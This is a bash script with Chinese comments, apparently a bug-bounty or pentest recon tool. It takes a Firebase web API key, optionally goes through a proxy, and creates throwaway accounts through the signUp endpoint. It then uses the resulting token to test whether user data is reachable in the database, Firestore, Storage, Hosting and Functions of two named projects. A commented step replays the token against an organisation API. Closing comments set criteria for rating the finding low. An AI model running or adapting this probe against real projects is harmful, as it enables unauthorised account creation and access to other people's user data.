#!/usr/bin/env bash
# 用法: KEY=<web api key> PROXY=http://us-egress:3128 bash firebase_consumer_probe.sh
# 判据: 只有返回 200 且带业务数据（非 error/Not Found/Site Not Found）才算找到消费方。
KEY="${KEY:?need web api key}"; PROXY="${PROXY:-}"
CURL=(curl -s -m 15 ${PROXY:+-x "$PROXY"})

# 1) 项目配置与授权域（决定去哪找前端）
"${CURL[@]}" "https://identitytoolkit.googleapis.com/v1/projects?key=$KEY"

# 2) 铸身份（无需 App Check）
TS=$(date +%s)
R=$("${CURL[@]}" -H 'Content-Type: application/json' \
  -d "{\"email\":\"qa.$TS@example.com\",\"password\":\"Qa!$TS#Str0ng\",\"returnSecureToken\":true}" \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY")
T=$(python3 -c 'import sys,json;print(json.load(sys.stdin).get("idToken",""))' <<<"$R")
UID_=$(python3 -c 'import sys,json;print(json.load(sys.stdin).get("localId",""))' <<<"$R")
python3 -c 'import base64,json,sys;t=sys.argv[1].split(".")[1];t+="="*(-len(t)%4);print(json.dumps(json.loads(base64.urlsafe_b64decode(t)),indent=1))' "$T"

# 3) 逐个消费方探测（project id 用 aud 的字符串，不是项目号）
for P in skatersz-live skatersz-uat; do
  for U in \
    "https://$P.firebaseio.com/.json?auth=$T" \
    "https://$P.firebaseio.com/users.json?auth=$T" \
    "https://$P-default-rtdb.firebaseio.com/.json?auth=$T"; do
    printf '%-70s ' "$U"; "${CURL[@]}" -o /dev/null -w '%{http_code}\n' "$U"; done
  printf '%-70s ' "firestore $P"; "${CURL[@]}" -H "Authorization: Bearer $T" -o /dev/null -w '%{http_code}\n' \
    "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/users?pageSize=1"
  printf '%-70s ' "storage $P"; "${CURL[@]}" -H "Authorization: Bearer $T" -o /dev/null -w '%{http_code}\n' \
    "https://firebasestorage.googleapis.com/v0/b/$P.appspot.com/o"
  printf '%-70s ' "hosting $P"; "${CURL[@]}" -o /dev/null -w '%{http_code}\n' "https://$P.web.app/"
  printf '%-70s ' "functions $P"; "${CURL[@]}" -o /dev/null -w '%{http_code}\n' "https://us-central1-$P.cloudfunctions.net/"
done

# 4) authorizedDomains 逐个 dig；NODATA 即无前端
# 5) 跨项目信任: 把 token 交给同组织线上 API（改 URL 即可）
#    curl -H "Authorization: Bearer $T" -H "X-User-ID: $UID_" https://api.example.com/users/$UID_/permissions
#    401 invalid access token => 后端校验 aud，不可跨项目
# 结论口径: RTDB 401 Permission denied / Firestore SERVICE_DISABLED / Storage 404 / Hosting Site Not Found /
#           Functions 404 / AppEngine 无应用 / 授权域全 NODATA => 无可达消费方，维持 low，别继续爆破。
